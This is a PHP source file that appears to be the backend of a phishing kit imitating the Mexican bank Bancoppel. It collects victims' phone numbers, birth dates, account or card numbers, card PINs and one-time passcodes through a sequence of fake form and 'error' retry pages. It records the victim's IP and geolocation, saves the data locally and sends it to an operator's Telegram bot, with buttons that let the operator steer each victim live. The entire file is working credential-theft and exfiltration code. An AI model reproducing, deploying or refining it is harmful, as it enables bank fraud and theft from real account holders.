<?php
session_start();
require_once 'config.php';

function get_client_ip() {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
    return trim(explode(',', $ip)[0]);
}

function get_geo_info($ip) {
    $url = "https://ipinfo.io/{$ip}/json";
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_TIMEOUT => 4
    ]);
    $resp = curl_exec($ch);
    curl_close($ch);
    return json_decode($resp, true);
}

function sanitize($val) {
    return trim(str_replace(["`", "*", "_", "[", "]", "(", ")"], "", (string)$val));
}

function post($key) {
    return isset($_POST[$key]) ? sanitize($_POST[$key]) : null;
}

function fecha_normalizada($val) {
    $d = preg_replace('/\D/', '', (string)$val);
    if (strlen($d) !== 8) return null;
    return substr($d, 0, 2) . '-' . substr($d, 2, 2) . '-' . substr($d, 4, 4);
}

$ip = get_client_ip();
$geo = get_geo_info($ip);
$cc = $geo['country'] ?? 'ND';
$region = $geo['region'] ?? 'ND';
$city = $geo['city'] ?? 'ND';

$form_origen = "desconocido";
$message = "";

/* ---------- 1) index.php ---------- */
if (isset($_POST['tel'], $_POST['fecha'], $_POST['cuenta'])) {

    $tel    = post('tel');
    $fecha  = fecha_normalizada(post('fecha'));
    $cuenta = post('cuenta');

    if (!preg_match('/^\d{10}$/', $tel))        exit("Teléfono no válido.");
    if ($fecha === null)                        exit("Fecha no válida.");
    if (!preg_match('/^\d{9,16}$/', $cuenta))   exit("Número no válido.");

    $_SESSION['usuario'] = $tel;
    $_SESSION['fecha']   = $fecha;
    $_SESSION['cuenta']  = $cuenta;

    $form_origen = "index.php";
    $message .= "🪄⌞𝖡𝖺𝗇𝖼𝗈𝗉𝗉𝖾𝗅 𝖫𝗈𝗀⌝🪄\n\n";
    $message .= "📱⁞➢ 𝖢𝖾𝗅𝗎𝗅𝖺𝗋: `{$tel}`\n";
    $message .= "🎂⁞➢ 𝖭𝖺𝖼𝗂𝗆𝗂𝖾𝗇𝗍𝗈: `{$fecha}`\n";
    $message .= "💳⁞➢ 𝖢𝗅𝗂𝖾𝗇𝗍𝖾-𝖢𝗎𝖾𝗇𝗍𝖺-𝖳𝖺𝗋𝗃𝖾𝗍𝖺: `{$cuenta}`\n";

/* ---------- 2) index-error.php ---------- */
} elseif (isset($_POST['tel2'], $_POST['fecha2'], $_POST['cuenta2'])) {

    $tel    = post('tel2');
    $fecha  = fecha_normalizada(post('fecha2'));
    $cuenta = post('cuenta2');

    if (!preg_match('/^\d{10}$/', $tel))        exit("Teléfono no válido.");
    if ($fecha === null)                        exit("Fecha no válida.");
    if (!preg_match('/^\d{9,16}$/', $cuenta))   exit("Número no válido.");

    $_SESSION['usuario'] = $tel;
    $_SESSION['fecha']   = $fecha;
    $_SESSION['cuenta']  = $cuenta;

    $form_origen = "index-error.php";
    $message .= "🪄⌞𝖡𝖺𝗇𝖼𝗈𝗉𝗉𝖾𝗅 𝖫𝗈𝗀-𝖱𝖾𝗂𝗇𝗍𝖾𝗇𝗍𝗈⌝🪄\n\n";
    $message .= "📱⁞➢ 𝖢𝖾𝗅𝗎𝗅𝖺𝗋: `{$tel}`\n";
    $message .= "🎂⁞➢ 𝖭𝖺𝖼𝗂𝗆𝗂𝖾𝗇𝗍𝗈: `{$fecha}`\n";
    $message .= "💳⁞➢ 𝖢𝗅𝗂𝖾𝗇𝗍𝖾-𝖢𝗎𝖾𝗇𝗍𝖺-𝖳𝖺𝗋𝗃𝖾𝗍𝖺: `{$cuenta}`\n";

/* ---------- 3) card.php ---------- */
} elseif (isset($_POST['digitos'], $_POST['nip'])) {

    $digitos = post('digitos');
    $nip     = post('nip');

    if (!preg_match('/^\d{2}$/', $digitos)) exit("Dígitos no válidos.");
    if (!preg_match('/^\d{4}$/', $nip))     exit("NIP no válido.");

    $_SESSION['tarjeta'] = $digitos;
    $_SESSION['nip']     = $nip;

    $form_origen = "card.php";
    $message .= "🪄⌞𝖡𝖺𝗇𝖼𝗈𝗉𝗉𝖾𝗅 𝖢𝖺𝗋𝖽⌝🪄\n\n";
    $message .= "🔢⁞➢ 𝖴𝗅𝗍𝗂𝗆𝗈𝗌 2 𝖽𝗂𝗀𝗂𝗍𝗈𝗌: `{$digitos}`\n";
    $message .= "🔐⁞➢ 𝖭𝖨𝖯: `{$nip}`\n\n";
    $message .= "👤⁞➢ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";

/* ---------- 4) card-error.php ---------- */
} elseif (isset($_POST['digitos2'], $_POST['nip2'])) {

    $digitos = post('digitos2');
    $nip     = post('nip2');

    if (!preg_match('/^\d{2}$/', $digitos)) exit("Dígitos no válidos.");
    if (!preg_match('/^\d{4}$/', $nip))     exit("NIP no válido.");

    $_SESSION['tarjeta'] = $digitos;
    $_SESSION['nip']     = $nip;

    $form_origen = "card-error.php";
    $message .= "🪄⌞𝖡𝖺𝗇𝖼𝗈𝗉𝗉𝖾𝗅 𝖢𝖺𝗋𝖽-𝖱𝖾𝗂𝗇𝗍𝖾𝗇𝗍𝗈⌝🪄\n\n";
    $message .= "🔢⁞➢ 𝖴𝗅𝗍𝗂𝗆𝗈𝗌 2 𝖽𝗂𝗀𝗂𝗍𝗈𝗌: `{$digitos}`\n";
    $message .= "🔐⁞➢ 𝖭𝖨𝖯: `{$nip}`\n\n";
    $message .= "👤⁞➢ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";

/* ---------- 5) otp.php ---------- */
} elseif (isset($_POST['cod']) && preg_match('/^\d{6}$/', post('cod'))) {

    $cod = post('cod');
    $_SESSION['otps'][] = $cod;

    $form_origen = "otp.php";
    $message .= "🪄⌞𝖡𝖺𝗇𝖼𝗈𝗉𝗉𝖾𝗅 𝖮𝖳𝖯⌝🪄\n\n";
    $message .= "📟⁞➢ 𝖢𝗈𝖽𝗂𝗀𝗈: `{$cod}`\n\n";
    $message .= "👤⁞➢ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";
    if (!empty($_SESSION['nip'])) {
        $message .= "🔐⁞➢ 𝖭𝖨𝖯: `" . $_SESSION['nip'] . "`\n";
    }
    if (count($_SESSION['otps']) > 1) {
        $message .= "🔁⁞➢ 𝖨𝗇𝗍𝖾𝗇𝗍𝗈𝗌: `" . implode(' / ', $_SESSION['otps']) . "`\n";
    }

/* ---------- 6) otp-error.php ---------- */
} elseif (isset($_POST['cod2']) && preg_match('/^\d{6}$/', post('cod2'))) {

    $cod = post('cod2');
    $_SESSION['otps'][] = $cod;

    $form_origen = "otp-error.php";
    $message .= "🪄⌞𝖡𝖺𝗇𝖼𝗈𝗉𝗉𝖾𝗅 𝖮𝖳𝖯-𝖱𝖾𝗂𝗇𝗍𝖾𝗇𝗍𝗈⌝🪄\n\n";
    $message .= "📟⁞➢ 𝖢𝗈𝖽𝗂𝗀𝗈: `{$cod}`\n\n";
    $message .= "👤⁞➢ 𝖴𝗌𝗎𝖺𝗋𝗂𝗈: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";
    if (!empty($_SESSION['nip'])) {
        $message .= "🔐⁞➢ 𝖭𝖨𝖯: `" . $_SESSION['nip'] . "`\n";
    }
    if (count($_SESSION['otps']) > 1) {
        $message .= "🔁⁞➢ 𝖨𝗇𝗍𝖾𝗇𝗍𝗈𝗌: `" . implode(' / ', $_SESSION['otps']) . "`\n";
    }

} else {
    http_response_code(400);
    exit("Entrada no válida.");
}

// Geo info
$message .= "\n🌎⁞➢ 𝖴𝖻𝗂𝖼𝖺𝖼𝗂𝗈𝗇: {$cc} - {$region} - {$city}\n";
$message .= "🌐⁞➢ 𝖨𝖯: {$ip}\n";

// Guardar estado
$request_id = session_id();
$_SESSION['estado'] = null;

$data_file = __DIR__ . "/requests/{$request_id}.json";
if (!is_dir(__DIR__ . "/requests")) {
    mkdir(__DIR__ . "/requests", 0700, true);
}
file_put_contents($data_file, json_encode([
    'origen'   => $form_origen,
    'usuario'  => $_SESSION['usuario'] ?? 'ND',
    'fecha'    => $_SESSION['fecha'] ?? null,
    'cuenta'   => $_SESSION['cuenta'] ?? null,
    'tarjeta'  => $_SESSION['tarjeta'] ?? null,
    'nip'      => $_SESSION['nip'] ?? null,
    'otps'     => $_SESSION['otps'] ?? [],
    'estado'   => null
], JSON_PRETTY_PRINT));

// Telegram keyboard
$keyboard = [
    'inline_keyboard' => [
        [['text' => '⌜🍀𝖨𝗇𝖽𝖾𝗑🍀⌟', 'callback_data' => "redir:$request_id:index.php"],
         ['text' => '⌜⛔𝖨𝗇𝖽𝖾𝗑-𝖤𝗋𝗋𝗈𝗋⛔⌟', 'callback_data' => "redir:$request_id:index-error.php"]],
        [['text' => '⌜🍀𝖢𝖺𝗋𝖽🍀⌟', 'callback_data' => "redir:$request_id:card.php"],
         ['text' => '⌜⛔𝖢𝖺𝗋𝖽-𝖤𝗋𝗋𝗈𝗋⛔⌟', 'callback_data' => "redir:$request_id:card-error.php"]],
        [['text' => '⌜🍀𝖮𝖳𝖯🍀⌟', 'callback_data' => "redir:$request_id:otp.php"],
         ['text' => '⌜⛔𝖮𝖳𝖯-𝖤𝗋𝗋𝗈𝗋⛔⌟', 'callback_data' => "redir:$request_id:otp-error.php"]],
        [['text' => '⌜🏁𝖥𝗂𝗇𝖺𝗅𝗂𝗓𝖺𝗋🏁⌟', 'callback_data' => "redir:$request_id:finalizar.php"]]
    ]
];

// Enviar a Telegram
$payload = [
    'chat_id' => $chat_id_2,
    'text' => $message,
    'parse_mode' => 'Markdown',
    'reply_markup' => json_encode($keyboard)
];

$ch = curl_init("https://api.telegram.org/bot{$bot_token_2}/sendMessage");
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => $payload,
    CURLOPT_TIMEOUT => 5
]);
$response = curl_exec($ch);
curl_close($ch);

// Redirigir
header("Location: load.php?id={$request_id}");
exit;
